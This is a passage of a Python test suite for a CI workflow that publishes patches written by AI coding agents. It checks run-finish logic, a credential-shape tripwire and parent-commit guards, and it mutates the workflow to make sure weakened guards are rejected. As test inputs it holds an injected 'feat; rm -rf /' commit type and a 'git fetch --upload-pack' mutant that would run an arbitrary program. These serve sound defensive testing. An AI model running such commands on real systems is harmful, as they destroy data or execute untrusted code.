                with self.subTest(job=job, case=case), tempfile.TemporaryDirectory() as tmp:
                    result, output, _ = self.run_tree(job, tmp, **kwargs)
                    self.assertNotEqual(result.returncode, 0)
                    self.assertTrue(output.startswith("problem=" + expected), output)
                    self.assertNotIn(KEY, output + result.stdout + result.stderr)

    def test_a_finished_run_still_owes_its_body_and_its_red_run(self):
        """The allow case's other half: a model step that finished is held to
        both, as ever."""
        for job in self.JOBS:
            def red(t):
                (t / ".agent/red-run.txt").write_text("$ make test\nexit 1\n")
                (t / ".agent/red-run-12.txt").write_text("$ make test\nexit 1\n")

            with self.subTest(job=job, missing="body"), tempfile.TemporaryDirectory() as tmp:
                result, output, _ = self.run_tree(job, tmp, outcome="success", extra=red)
                self.assertNotEqual(result.returncode, 0)
                self.assertEqual(output, "problem=the agent wrote no non-empty .agent/pr-body.md\n")
            with self.subTest(job=job, missing="red"), tempfile.TemporaryDirectory() as tmp:
                result, output, _ = self.run_tree(job, tmp, outcome="success", body=True)
                self.assertNotEqual(result.returncode, 0)
                self.assertIn("RED run", output)
            with self.subTest(job=job, missing="nothing"), tempfile.TemporaryDirectory() as tmp:
                result, _, t = self.run_tree(job, tmp, outcome="success", body=True, extra=red)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertIn("half a feature", (t / ".agent/agent.patch").read_text())

    def test_collect_holds_a_run_finished_past_its_turn_cap_to_everything(self):
        """The model step `failure`, its own result `success`: finished (a live
        run ended normally past --max-turns and was salvaged as a
        draft). It owes what a finished run owes — the RED run its issue asks
        and a body of its own — and with both, it is collected."""
        def red(t):
            (t / ".agent/red-run.txt").write_text("$ make test\nexit 1\n")
            (t / ".agent/red-run-12.txt").write_text("$ make test\nexit 1\n")

        for job in self.JOBS:
            with self.subTest(job=job, owes="red run"), tempfile.TemporaryDirectory() as tmp:
                result, output, _ = self.run_tree(job, tmp, body=True, finished="true")
                self.assertNotEqual(result.returncode, 0)
                self.assertIn("RED run", output)
            with self.subTest(job=job, owes="body"), tempfile.TemporaryDirectory() as tmp:
                result, output, _ = self.run_tree(job, tmp, extra=red, finished="true")
                self.assertEqual(output, "problem=the agent wrote no non-empty .agent/pr-body.md\n")
            with self.subTest(job=job, owes="nothing missing"), tempfile.TemporaryDirectory() as tmp:
                result, _, t = self.run_tree(job, tmp, body=True, extra=red, finished="true")
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual((t / ".agent/pr-body.md").read_text(), "the model's own body\n")

    def run_finished(self, job, outcome, subtype):
        st = step(BASE, job, "finished")
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "out"
            env = {"PATH": os.defpath, "GITHUB_OUTPUT": str(out), "MODEL_OUTCOME": outcome, "STOP_REASON": subtype}
            result = run_bash(st["run"], tmp, env)
            self.assertEqual(result.returncode, 0, result.stderr)
            return out.read_text()

    def test_finished_is_decided_by_the_outcome_and_a_success_past_the_cap(self):
        """The one decision every consumer reads: the runner's `success`, or a
        `failure` whose own result is exactly `success`. Cancelled, every other
        subtype and none at all stay unfinished. OpenCode's stream has no
        result, so its verdict is the outcome alone."""
        cases = (("success", "", True), ("success", "error_max_turns", True),
                 ("failure", "success", True), ("failure", "error_max_turns", False),
                 ("failure", "error_during_execution", False), ("failure", "", False),
                 ("cancelled", "success", False), ("cancelled", "", False),
                 ("failure", "success ", False), ("failure", "Success", False), ("", "success", False))
        for job in self.JOBS:
            for outcome, subtype, finished in cases:
                if job == "agent-opencode" and outcome == "failure" and subtype == "success":
                    finished = False
                with self.subTest(job=job, outcome=outcome, subtype=subtype):
                    self.assertEqual(self.run_finished(job, outcome, subtype),
                                     "finished=%s\n" % ("true" if finished else "false"))

    def test_finished_widened_or_narrowed_is_rejected(self):
        def any_subtype(w, job):
            st = step(w, job, "finished")
            st["run"] = st["run"].replace('[ "$STOP_REASON" = "success" ]', '[ -n "$STOP_REASON" ]', 1)

        def cancelled_too(w, job):
            st = step(w, job, "finished")
            st["run"] = st["run"].replace('[ "$MODEL_OUTCOME" = "failure" ] && ', "", 1)

        def outcome_only(w, job):
            st = step(w, job, "finished")
            head, tail = st["run"].split("elif ", 1)
            st["run"] = head + tail.split("\n", 2)[2]

        def from_a_file(w, job):
            step(w, job, "finished")["env"]["STOP_REASON"] = "${{ steps.collect.outputs.problem }}"

        def output_from_collect(w, job):
            w["jobs"][job]["outputs"]["finished"] = "${{ steps.collect.outputs.problem }}"

        def diagnose_can_stop_collect(w, job):
            del step(w, job, "diagnose")["continue-on-error"]

        def after_collect(w, job):
            js = w["jobs"][job]["steps"]
            fin = step(w, job, "finished")
            js.remove(fin)
            js.insert(js.index(step(w, job, "collect")) + 1, fin)

        def diagnose_after_collect(w, job):
            js = w["jobs"][job]["steps"]
            d = step(w, job, "diagnose")
            js.remove(d)
            js.insert(js.index(step(w, job, "collect")) + 1, d)

        cases = ((any_subtype, "decides whether the run finished in one exact step"),
                 (cancelled_too, "decides whether the run finished in one exact step"),
                 (outcome_only, "decides whether the run finished in one exact step"),
                 (from_a_file, "decides whether the run finished in one exact step"),
                 (output_from_collect, "exposes Collect's refusal as `collect_problem`"),
                 (diagnose_can_stop_collect, "before Collect, and cannot stop it"),
                 (after_collect, "collects the patch after the sanitiser and"),
                 (diagnose_after_collect, "collects the patch after the sanitiser and"))
        for job in ("agent", "agent-epic"):
            for mutate, expect in cases:
                with self.subTest(job=job, mutation=mutate.__name__):
                    workflow = copy.deepcopy(BASE)
                    mutate(workflow, job)
                    self.assertNotEqual(workflow, BASE, "the mutant changed nothing")
                    self.assert_fails_with(workflow, expect)
        # A mutant reading every success past the cap as unfinished loses the
        # run's verdict, not only the pin.
        mutant = step(BASE, "agent", "finished")["run"].replace(
            '[ "$STOP_REASON" = "success" ]', '[ "$STOP_REASON" = "never" ]', 1)
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "out"
            run_bash(mutant, tmp, {"PATH": os.defpath, "GITHUB_OUTPUT": str(out),
                                   "MODEL_OUTCOME": "failure", "STOP_REASON": "success"})
            self.assertEqual(out.read_text(), "finished=false\n")
        # OpenCode's step widened to read a subtype it never has.
        workflow = copy.deepcopy(BASE)
        js = workflow["jobs"]["agent-opencode"]["steps"]
        js[js.index(step(workflow, "agent-opencode", "finished"))] = copy.deepcopy(step(BASE, "agent", "finished"))
        self.assert_fails_with(workflow, "job `agent-opencode` decides whether the run finished in one exact step")

    def test_an_outcome_neither_finished_nor_failed_is_refused(self):
        """A cancelled run never reaches Collect, which keeps the implicit
        success(); were one to, or an outcome be lost, nothing is collected."""
        for job in self.JOBS:
            for outcome in ("cancelled", "skipped", "", "Success", "success\n"):
                with self.subTest(job=job, outcome=outcome), tempfile.TemporaryDirectory() as tmp:
                    result, output, t = self.run_tree(job, tmp, outcome=outcome, body=True)
                    self.assertNotEqual(result.returncode, 0)
                    self.assertEqual(output, "problem=the model step neither finished nor failed, "
                                             "so nothing is collected\n")
                    self.assertFalse((t / ".agent/agent.patch").exists())


class PublishTripwire(GitFixtures, Checker):
    """publish's authoritative scan, on a fresh runner, before the push."""

    def tripwire(self, workflow):
        return named(workflow, "publish", "Refuse a credential shape in .agent/ and the verified diff")

    def test_publish_refuses_a_key_shape_and_never_prints_it(self):
        run = self.tripwire(BASE)["run"]
        for where in (None, "prose", "body", "composed", "no-composed", "synthesis", "no-synthesis", "red", "patch",
                      "binary", "alphabet"):
            with self.subTest(where=where), tempfile.TemporaryDirectory() as tmp:
                env = self.git_fixture(tmp)
                t = Path(tmp)
                env["RUNNER_TEMP"] = str(t / "rt")
                (t / "rt").mkdir()
                (t / ".agent").mkdir()
                (t / ".agent/pr-body.md").write_text("body\n" + (KEY if where == "body" else ""))
                # The body the pull request opens with: absent, the scan
                # cannot vouch for it and refuses.
                if where != "no-composed":
                    (t / ".agent-pr").mkdir()
                    (t / ".agent-pr/pr-body.md").write_text("body\n" + (KEY if where == "composed" else ""))
                # The one review comment the synthesis job hands publish:
                # absent, the scan cannot vouch for it either.
                if where != "no-synthesis":
                    (t / ".agent-synthesis").mkdir()
                    (t / ".agent-synthesis/synthesis.md").write_text("review\n" + (KEY if where == "synthesis" else ""))
                if where == "prose":
                    (t / "src.txt").write_text(PROSE)
                if where == "red":
                    (t / ".agent/red-run.txt").write_text(KEY)
                if where == "patch":
                    (t / "src.txt").write_text(KEY)
                if where == "alphabet":
                    (t / "src.txt").write_text("token = " + ALPHABET_KEY + "\n")
                if where == "binary":
                    (t / "blob.bin").write_bytes(b"\0\1" + KEY.encode())
                env["PARENT"] = "HEAD"
                idx = dict(env, GIT_INDEX_FILE=str(t / "rt/agent.idx"))
                subprocess.run(["git", "read-tree", "HEAD"], cwd=tmp, env=idx, check=True)
                for f in ("src.txt", "blob.bin"):
                    if (t / f).exists():
                        subprocess.run(["git", "add", f], cwd=tmp, env=idx, check=True)
                result = run_bash(run, tmp, env)
                if where in (None, "prose"):
                    self.assertEqual(result.returncode, 0, result.stderr)
                else:
                    self.assertNotEqual(result.returncode, 0)
                    self.assertIn("credential shape", result.stderr)
                self.assertNotIn(KEY, result.stdout + result.stderr)

    def test_publish_tripwire_removed_or_weakened_is_rejected(self):
        def removed(w):
            job_steps(w, "publish").remove(self.tripwire(w))

        def ignorable(w):
            self.tripwire(w)["continue-on-error"] = True

        def binary_only(w):
            st = self.tripwire(w)
            st["run"] = st["run"].replace("-p --text --no-renames", "--binary --no-renames")

        def fail_open(w):
            st = self.tripwire(w)
            st["run"] = st["run"].replace('if [ "$status" -ne 1 ]', 'if [ "$status" -eq 0 ]', 1)

        def other_grep(w):
            self.tripwire(w)["run"] += 'grep -aEq -- "$shape" .agent/pr-body.md\n'

        def composed_unscanned(w):
            st = self.tripwire(w)
            st["run"] = st["run"].replace('"$shape" .agent .agent-pr', '"$shape" .agent')

        def composed_after_the_tripwire(w):
            steps = job_steps(w, "publish")
            for st in [s for s in steps if (s.get("with") or {}).get("path") == ".agent-pr"]:
                steps.remove(st)
                steps.insert(steps.index(self.tripwire(w)) + 1, st)

        def after_push(w):
            st = job_steps(w, "publish")
            trip = self.tripwire(w)
            st.remove(trip)
            st.insert(st.index(named(w, "publish", "Push the verified commit to a literal agent ref")) + 1, trip)

        self.cases(((removed, "scans what it would publish for a key shape"),
                    (ignorable, "tripwire in `publish` is unconditional"),
                    (binary_only, "scans .agent/ and the verified diff as text"),
                    (fail_open, "refuses on a match or an error"),
                    (other_grep, "runs grep only as the key-shape tripwire"),
                    (composed_unscanned, "runs grep only as the key-shape tripwire"),
                    (composed_after_the_tripwire, "publish downloads the composed body before the tripwire"),
                    (after_push, "after the boundary and before the push")))

    def commit_type_block(self):
        build = step(BASE, "publish", "build")["run"]
        return build[build.index("type=feat"):build.index("\n{\n", build.index("type=feat"))]

    def run_commit_type_block(self, tmp, content):
        t = Path(tmp)
        (t / ".agent").mkdir()
        if content is not None:
            (t / ".agent/commit-type").write_bytes(content.encode())
        output = t / "output"
        result = subprocess.run(["bash", "-e", "-c", self.commit_type_block() + '\nprintf %s "$type"\n'],
                                cwd=tmp, env={"PATH": os.defpath, "GITHUB_OUTPUT": str(output)},
                                capture_output=True, text=True, timeout=HANG_TIMEOUT)
        return result, output.read_text() if output.exists() else ""

    def test_publish_reads_the_commit_type_from_a_closed_list(self):
        # A NUL byte is dropped by bash on `$(< file)`, so `f<NUL>ix` is `fix`:
        # still an allowed word, which is why the drop is harmless.
        cases = [(None, "feat"), ("f\0ix\n", "fix")] + [(t + "\n", t) for t in self.TYPES] \
            + [("feat; rm -rf /\n", None), ("feat\nfix\n", None), ("chore x\n", None),
               ("build\n", None), (" feat\n", None), ("FEAT\n", None), ("", None)]
        for content, expected in cases:
            with self.subTest(content=content), tempfile.TemporaryDirectory() as tmp:
                result, output = self.run_commit_type_block(tmp, content)
                if expected is None:
                    self.assertNotEqual(result.returncode, 0)
                    self.assertEqual((result.stdout, result.stderr), ("", self.TYPE_REFUSAL))
                    self.assertEqual(output, "problem=" + self.TYPE_PROBLEM + "\n")
                else:
                    self.assertEqual((result.returncode, result.stdout), (0, expected), result.stderr)
                    self.assertEqual(output, "")

    def test_commit_type_mutants_are_rejected(self):
        def any_type(wf):
            st = step(wf, "publish", "build")
            st["run"] = st["run"].replace('[ "$raw" = ci ]; then', '[ "$raw" = ci ] || true; then')

        def echoed(wf):
            st = step(wf, "publish", "build")
            st["run"] = st["run"].replace('nothing is published" >&2', 'nothing is published: $raw" >&2')

        def no_problem(wf):
            wf["jobs"]["publish"]["outputs"]["problem"] = "${{ steps.cap.outputs.problem }}"

        self.cases(((any_type, "exact allowlisted block"), (echoed, "exact allowlisted block"),
                    (no_problem, "carries the cap's refusal, the parent's, the guards' "
                                 "reading, the boundary's, the migration check's, the commit type's")))

    def test_a_retired_change_class_anywhere_in_github_is_rejected(self):
        # The probe exists only in the checker's view of the tree: written to
        # disk it showed in every concurrent suite's scan of .github/ — make
        # harness runs them all at once — and failed tests expecting a pass.
        probe = ROOT / ".github" / "retired-class-probe.txt"
        rglob, is_file = Path.rglob, Path.is_file

        def with_probe(self_, pattern):
            found = list(rglob(self_, pattern))
            return iter(found + [probe] if self_ == ROOT / ".github" else found)

        with patch.object(Path, "rglob", with_probe), \
                patch.object(Path, "is_file", lambda p_: p_ == probe or is_file(p_)):
            status, output = evaluate_files({WORKFLOW: yaml.safe_dump(BASE), probe: "agent:" + "refactor\n"})
        failures = [line for line in output.splitlines() if "FAIL" in line]
        self.assertNotEqual(status, 0, output)
        self.assertTrue(any("names a retired change class" in line for line in failures), "\n".join(failures))
        self.assertFalse(probe.exists(), "the probe must never reach the disk")

    def test_the_retired_class_probe_is_the_reason_it_fails(self):
        """The same virtual tree without the probe passes: the test above fails
        for its probe, not for the patching around it."""
        rglob = Path.rglob
        with patch.object(Path, "rglob", lambda self_, pattern: iter(list(rglob(self_, pattern)))):
            status, output = evaluate_files({WORKFLOW: yaml.safe_dump(BASE)})
        self.assertEqual(status, 0, "\n".join(ln for ln in output.splitlines() if "FAIL" in ln))


class PublishBase(GitFixtures, Checker):
    """publish builds on the parent the review gated on — the synthesis'
    decision — and nowhere else: a parent the default branch does not hold,
    or one the final candidate does not apply to, refuses; and every guard
    reads the index that is pushed."""

    VERIFY = "Verify the patch in a throwaway index"

    def tripwire(self, workflow):
        return named(workflow, "publish", "Refuse a credential shape in .agent/ and the verified diff")

    def scratch(self, tmp, main_edit, patch_edit, event_edit=None):
        """origin's main at an event commit — holding what `event_edit` adds —
        the patch made against it, then main moved on by `main_edit` — a
        workflow file, say, which the job token may not push past — and a
        checkout of the event commit, as publish has. Returns (work, env,
        event sha, main sha)."""
        origin, work, author = Path(tmp) / "origin.git", Path(tmp) / "work", Path(tmp) / "author"
        env = self.git_fixture(tmp)

        def git(cwd, *a):
            return subprocess.run(["git", "-C", str(cwd)] + list(a), env=env, check=True,
                                  capture_output=True, text=True).stdout.strip()

        subprocess.run(["git", "init", "-q", "--bare", "-b", "main", str(origin)], env=env, check=True)
        subprocess.run(["git", "clone", "-q", str(origin), str(author)], env=env, check=True, capture_output=True)
        git(author, "checkout", "-q", "-b", "main")
        (author / "a.txt").write_text("a\n")
        (author / "b.txt").write_text("b\n")
        if event_edit:
            event_edit(author)
        git(author, "add", "-A")
        git(author, "commit", "-qm", "event")
        git(author, "push", "-q", "origin", "main")
        event = git(author, "rev-parse", "HEAD")
        patch_edit(author)
        # Staged first, so a file the patch adds is in it too.
        git(author, "add", "-A")
        patch_text = subprocess.run(["git", "-C", str(author), "diff", "--cached", "--binary"], env=env,
                                    check=True, capture_output=True, text=True).stdout
        git(author, "reset", "-q", "--hard")
        main_edit(author)
        git(author, "add", "-A")
        git(author, "commit", "-qm", "main moves on")
        git(author, "push", "-q", "origin", "main")
        main = git(author, "rev-parse", "HEAD")
        subprocess.run(["git", "clone", "-q", str(origin), str(work)], env=env, check=True, capture_output=True)
        git(work, "checkout", "-q", "--detach", event)
        (work / ".agent").mkdir()
        (work / ".agent/agent.patch").write_text(patch_text)
        (work / ".agent-pr").mkdir()
        (work / ".agent-pr/pr-body.md").write_text("Body.\n\nCloses #29\n")
        (work / ".agent-synthesis").mkdir()
        (work / ".agent-synthesis/synthesis.md").write_text("Review.\n")
        (Path(tmp) / "rt").mkdir()
        env.update(RUNNER_TEMP=str(Path(tmp) / "rt"), BASE="main", EVENT_SHA=event)
        return work, env, event, main

    def run_base(self, work, env, gated, run=None):
        """`base`, handed `gated` as the synthesis' parent, then PARENT as the
        runner resolves the one expression every guard reads: base's own
        `parent` output, which it writes only once every check held."""
        Path(env["GITHUB_OUTPUT"]).write_text("")
        base = step(BASE, "publish", "base")
        result = run_bash(run or base["run"], str(work), dict(env, GATED=gated, RENUMBER=base["env"]["RENUMBER"]))
        outputs = dict(ln.split("=", 1) for ln in Path(env["GITHUB_OUTPUT"]).read_text().splitlines() if "=" in ln)
        expr = " ".join(str(named(BASE, "publish", self.VERIFY)["env"]["PARENT"]).split())
        self.assertEqual(expr, "${{ steps.base.outputs.parent }}")
        return result, outputs, dict(env, PARENT=outputs.get("parent", ""))

    @staticmethod
    def side_commit(work, env):
        """A commit the default branch does not hold: what a parent that never
        was the default branch's looks like to publish."""
        def git(*a):
            return subprocess.run(["git", "-C", str(work)] + list(a), env=env, check=True,
                                  capture_output=True, text=True).stdout.strip()
        return git("commit-tree", git("write-tree"), "-p", "HEAD", "-m", "not on main")

    def build(self, work, env):
        build = run_bash(step(BASE, "publish", "build")["run"], str(work),
                         dict(env, ISSUE_TITLE="t", ISSUE_BODY="b", ISSUE_NUMBER="29", LOT_SHAS=""))
        self.assertEqual(build.returncode, 0, build.stderr)
        commit = Path(env["GITHUB_OUTPUT"]).read_text().split("commit=")[1].split()[0]
        return lambda *a: subprocess.run(["git", "-C", str(work)] + list(a), env=env, check=True,
                                         capture_output=True, text=True).stdout.strip(), commit

    def test_publish_builds_on_the_parent_the_gate_chose(self):
        """A downstream-project run's shape: the default branch changed a workflow
        file after the run started, and the gate ran on the default branch as
        it is now: the commit is built on that parent and carries its workflow
        file unchanged, and every guard's diff is the patch alone."""
        def main_edit(t):
            (t / ".github/workflows").mkdir(parents=True)
            (t / ".github/workflows/x.yml").write_text("name: x\n")

        def patch_edit(t):
            (t / "b.txt").write_text("b, patched\n")

        with tempfile.TemporaryDirectory() as tmp:
            work, env, event, main = self.scratch(tmp, main_edit, patch_edit)
            result, outputs, env = self.run_base(work, env, main)
            self.assertEqual((result.returncode, outputs), (0, {"parent": main, "reparented": "false", "renumbered": "false"}), result.stderr)
            self.assertEqual((work / ".agent-pr/pr-body.md").read_text(), "Body.\n\nCloses #29\n")
            self.assertFalse((Path(env["RUNNER_TEMP"]) / "agent.idx").exists(), "the scratch index is removed")
            # The boundary step, run as it is, with a stub boundary recording
            # what it is handed: the patch's paths, never the default branch's.
            verify = named(BASE, "publish", self.VERIFY)["run"]
            fake = Path(tmp) / "boundary-in"
            stubbed = verify.replace(GUARD, "tr '\\0' '\\n' > %s" % fake)
            self.assertNotEqual(stubbed, verify)
            r = run_bash(stubbed, str(work), env)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertEqual(fake.read_text().split(), ["b.txt"])
            trip = run_bash(self.tripwire(BASE)["run"], str(work), env)
            self.assertEqual(trip.returncode, 0, trip.stderr)
            text = (Path(env["RUNNER_TEMP"]) / "agent-text.patch").read_text()
            self.assertIn("b, patched", text)
            self.assertNotIn("x.yml", text)
            git, commit = self.build(work, env)
            self.assertEqual(git("log", "-1", "--format=%P", commit), main)
            self.assertEqual(git("show", "%s:.github/workflows/x.yml" % commit), "name: x")
            self.assertEqual(git("show", "%s:b.txt" % commit), "b, patched")

    def test_publish_holds_the_patch_to_the_guards_of_the_commit_it_is_built_on(self):
        """The default branch narrowed its allowlist while the model ran: the
        commit is built on it, so its allowlist is the one that judges the
        patch, and a path only the event commit's still grants is refused.
        The must-remain-allowed half: a default branch that still grants the
        path passes the same patch."""
        def event_edit(t):
            g = t / ".github"
            g.mkdir()
            for f in ("agent-write-boundary", "agent-denied-names"):
                shutil.copy(ROOT / ".github" / f, g / f)
            (g / "agent-allowed-paths").write_text("a.txt\nb.txt\n")
            (g / "agent-migration-check").write_text("# the event's check\n")
            (g / "agent-migrations").write_text("# the event's list\n")

        def patch_edit(t):
            (t / "b.txt").write_text("b, patched\n")

        guards = step(BASE, "publish", "guards")
        for narrowed in (True, False):
            def main_edit(t, narrowed=narrowed):
                (t / ".github/agent-allowed-paths").write_text("a.txt\n" if narrowed else "a.txt\nb.txt\nc.txt\n")
                (t / ".github/agent-migrations").write_text("# main's list\n")

            with self.subTest(narrowed=narrowed), tempfile.TemporaryDirectory() as tmp:
                work, env, _, main = self.scratch(tmp, main_edit, patch_edit, event_edit)
                env["PATH"] = tool_path("git", "jq", "python3")
                result, outputs, env = self.run_base(work, env, main)
                self.assertEqual((result.returncode, outputs), (0, {"parent": main, "reparented": "false", "renumbered": "false"}), result.stderr)
                # The event checkout still grants b.txt: a guard read from it would pass.
                self.assertIn("b.txt", (work / ".github/agent-allowed-paths").read_text())
                taken = run_bash(guards["run"], str(work), dict(env, GUARDS=guards["env"]["GUARDS"]))
                self.assertEqual(taken.returncode, 0, taken.stderr)
                rt = Path(env["RUNNER_TEMP"]) / "guards"
                self.assertEqual((rt / "agent-migrations").read_text(), "# main's list\n")
                verify = run_bash(named(BASE, "publish", self.VERIFY)["run"], str(work), env)
                if narrowed:
                    self.assertNotEqual(verify.returncode, 0, verify.stdout)
                    self.assertIn("b.txt", verify.stderr)
                else:
                    self.assertEqual(verify.returncode, 0, verify.stderr)

    def test_publish_refuses_when_a_guard_is_missing_from_the_commit_it_is_built_on(self):
        """No guard on PARENT is no guard at all: nothing is published, and
        the reason reaches `report`."""
        guards = step(BASE, "publish", "guards")
        with tempfile.TemporaryDirectory() as tmp:
            work, env, _, main = self.scratch(tmp, lambda t: (t / "c.txt").write_text("c\n"),
                                              lambda t: (t / "b.txt").write_text("b2\n"))
            result, outputs, env = self.run_base(work, env, main)
            self.assertEqual(result.returncode, 0, result.stderr)
            taken = run_bash(guards["run"], str(work), dict(env, GUARDS=guards["env"]["GUARDS"]))
            self.assertNotEqual(taken.returncode, 0)
            self.assertIn("problem=.github/agent-write-boundary could not be read from the commit the patch is "
                          "built on", Path(env["GITHUB_OUTPUT"]).read_text())

    def test_publish_refuses_a_parent_the_default_branch_does_not_hold(self):
        """Never re-parented silently: a parent that is
        not an ancestor of the default branch as publish fetches it, none at
        all, or anything but a commit's forty hex digits, refuses with a
        problem `report` can word, and the body is left as `body` wrote it."""
        with tempfile.TemporaryDirectory() as tmp:
            work, env, event, main = self.scratch(tmp, lambda t: (t / "c.txt").write_text("c\n"),
                                                  lambda t: (t / "b.txt").write_text("b2\n"))
            for gated in (self.side_commit(work, env), "", "HEAD", "refs/remotes/origin/main", main[:12],
                          main + "\n"):
                with self.subTest(gated=gated or "none"):
                    result, outputs, _ = self.run_base(work, env, gated)
                    self.assertNotEqual(result.returncode, 0)
                    self.assertTrue(outputs.get("problem"), outputs)
                    self.assertNotIn("parent", outputs)
                    self.assertEqual((work / ".agent-pr/pr-body.md").read_text(), "Body.\n\nCloses #29\n")

    def test_publish_builds_on_the_runs_own_base_when_the_synthesis_chose_it(self):
        """The allow case beside the refusals: the default branch moved and no
        resolution was gated, so the synthesis chose the run's own base — an
        ancestor of the default branch — and the candidate applies there. The
        commit is built on it, the draft the synthesis decided saying so."""
        def main_edit(t):
            (t / "b.txt").write_text("b, main\n")

        def patch_edit(t):
            (t / "b.txt").write_text("b, patched\n")

        with tempfile.TemporaryDirectory() as tmp:
            work, env, event, main = self.scratch(tmp, main_edit, patch_edit)
            result, outputs, env = self.run_base(work, env, event)
            self.assertEqual((result.returncode, outputs), (0, {"parent": event, "reparented": "false", "renumbered": "false"}), result.stderr)
            self.assertEqual((work / ".agent-pr/pr-body.md").read_text(), "Body.\n\nCloses #29\n")
            idx = dict(env, GIT_INDEX_FILE=str(Path(env["RUNNER_TEMP"]) / "agent.idx"))
            for argv in (["git", "read-tree", event],
                         ["git", "apply", "--cached", "--whitespace=nowarn", ".agent/agent.patch"]):
                subprocess.run(argv, cwd=work, env=idx, check=True, capture_output=True)
            git, commit = self.build(work, env)
            self.assertEqual(git("log", "-1", "--format=%P", commit), event)

    def test_publish_refuses_a_candidate_that_does_not_apply_to_its_parent(self):
        """The gated parent and the final candidate disagree — the candidate
        does not apply there — so nothing is published, rather than a tree no
        gate ran on."""
        def main_edit(t):
            (t / "b.txt").write_text("b, main\n")

        def patch_edit(t):
            (t / "b.txt").write_text("b, patched\n")

        with tempfile.TemporaryDirectory() as tmp:
            work, env, event, main = self.scratch(tmp, main_edit, patch_edit)
            result, outputs, _ = self.run_base(work, env, main)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("does not apply to the commit the review gated on", outputs.get("problem", ""))
            self.assertNotIn("parent", outputs)
            self.assertFalse((Path(env["RUNNER_TEMP"]) / "agent.idx").exists(), "the scratch index is removed")

    def test_publish_refuses_when_the_default_branch_cannot_be_fetched(self):
        with tempfile.TemporaryDirectory() as tmp:
            work, env, _, _ = self.scratch(tmp, lambda t: (t / "c.txt").write_text("c\n"),
                                           lambda t: (t / "b.txt").write_text("b2\n"))
            work_main = subprocess.run(["git", "-C", str(work), "rev-parse", "refs/remotes/origin/main"], env=env,
                                       check=True, capture_output=True, text=True).stdout.strip()
            result, outputs, _ = self.run_base(work, dict(env, BASE="no-such-branch"), work_main)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("the default branch could not be fetched", outputs.get("problem", ""))

    def test_publish_base_weakened_is_rejected(self):
        """Each way the pushed index and the index the guards read can part,
        or the candidate can land on a parent no gate ran on: a guard diffing
        against HEAD, the commit built on HEAD, the parent taken from the
        event or left unchecked against the default branch, the check moved
        after the patch is read or applying it to the real index."""
        def verify(w):
            return named(w, "publish", self.VERIFY)

        def boundary_on_head(w):
            st = verify(w)
            st["run"] = st["run"].replace('--name-only "$PARENT"', "--name-only HEAD", 1)

        def tripwire_on_head(w):
            st = self.tripwire(w)
            st["run"] = st["run"].replace('--no-renames "$PARENT" >', "--no-renames HEAD >", 1)

        def migrations_on_head(w):
            st = step(w, "publish", "migrations")
            st["run"] = st["run"].replace('agent-migration-check" "$PARENT"', 'agent-migration-check" HEAD', 1)

        def commit_on_head(w):
            st = step(w, "publish", "build")
            st["run"] = st["run"].replace('-p "$PARENT"', "-p HEAD", 1)

        def verified_on_head(w):
            st = verify(w)
            st["run"] = st["run"].replace('git read-tree "$PARENT"', "git read-tree HEAD", 1)

        def one_step_on_main(w):
            step(w, "publish", "build")["env"]["PARENT"] = "refs/remotes/origin/main"

        def parent_elsewhere(w):
            step(w, "publish", "cap")["env"]["PARENT"] = step(w, "publish", "build")["env"]["PARENT"]

        def check_applies(w):
            st = step(w, "publish", "base")
            st["run"] = st["run"].replace("git apply --cached --check", "git apply --cached", 1)

        def every_step_on_the_event(w):
            for s in w["jobs"]["publish"]["steps"]:
                if "PARENT" in (s.get("env") or {}):
                    s["env"]["PARENT"] = "${{ github.sha }}"

        def parent_from_the_event(w):
            step(w, "publish", "base")["env"]["GATED"] = "${{ github.sha }}"

        def no_ancestry(w):
            st = step(w, "publish", "base")
            st["run"] = st["run"].replace("git merge-base --is-ancestor", "true", 1)

        def ancestry_ignorable(w):
            step(w, "publish", "base")["continue-on-error"] = True

        def any_parent_shape(w):
            st = step(w, "publish", "base")
            st["run"] = st["run"].replace('if ! [[ "$GATED" =~ ^[0-9a-f]{40}$ ]]; then', "if false; then", 1)

        def base_after_verify(w):
            js = w["jobs"]["publish"]["steps"]
            b = step(w, "publish", "base")
            js.remove(b)
            js.insert(js.index(step(w, "publish", "migrations")), b)

        def a_second_merge_base(w):
            st = step(w, "publish", "base")
            st["run"] += 'git merge-base HEAD "refs/remotes/origin/$BASE"\n'

        def fetch_runs_a_program(w):
            st = step(w, "publish", "base")
            st["run"] = st["run"].replace("git fetch --no-tags", "git fetch --upload-pack=.agent/x --no-tags", 1)

        def problem_unreported(w):
            w["jobs"]["publish"]["outputs"]["problem"] = w["jobs"]["publish"]["outputs"]["problem"].replace(
                "steps.base.outputs.problem || ", "", 1)

        def guards_on_head(w):
            st = step(w, "publish", "guards")
            st["run"] = st["run"].replace('"$PARENT:.github/$name"', '"HEAD:.github/$name"', 1)

        def guards_gone(w):
            w["jobs"]["publish"]["steps"].remove(step(w, "publish", "guards"))

        def guards_after_verify(w):
            js = w["jobs"]["publish"]["steps"]
            g = step(w, "publish", "guards")
            js.remove(g)
            js.insert(js.index(verify(w)) + 1, g)

        def names_from_the_checkout(w):
            step(w, "publish", "guards")["env"]["GUARDS"] = step(w, "publish", "guards")["env"]["GUARDS"].replace(
                " agent-denied-names", "", 1)

        def stale_boundary(w):
            st = verify(w)
            st["run"] = st["run"].replace(GUARD, STALE_GUARD, 1)

        cases = ((guards_on_head, "takes every guard and its data from PARENT's tree"),
                 (guards_gone, "takes every guard and its data from PARENT's tree"),
                 (guards_after_verify, "takes every guard and its data from PARENT's tree"),
                 (names_from_the_checkout, "takes every guard and its data from PARENT's tree"),
                 (stale_boundary, "reads a guard or its data from the event checkout"),
                 (boundary_on_head, "nothing follows $PARENT"),
                 (tripwire_on_head, "scans .agent/ and the verified diff as text"),
                 (migrations_on_head, "runs only known commands"),
                 (commit_on_head, "commits the verified tree on PARENT"),
                 (verified_on_head, "the verified index is built on PARENT"),
                 (one_step_on_main, "all read the base as PARENT"),
                 (parent_elsewhere, "all read the base as PARENT"),
                 (every_step_on_the_event, "all read the base as PARENT, the parent `base` vouched for"),
                 (check_applies, "publish takes the synthesis' parent by the exact step"),
                 (base_after_verify, "publish takes the synthesis' parent by the exact step"),
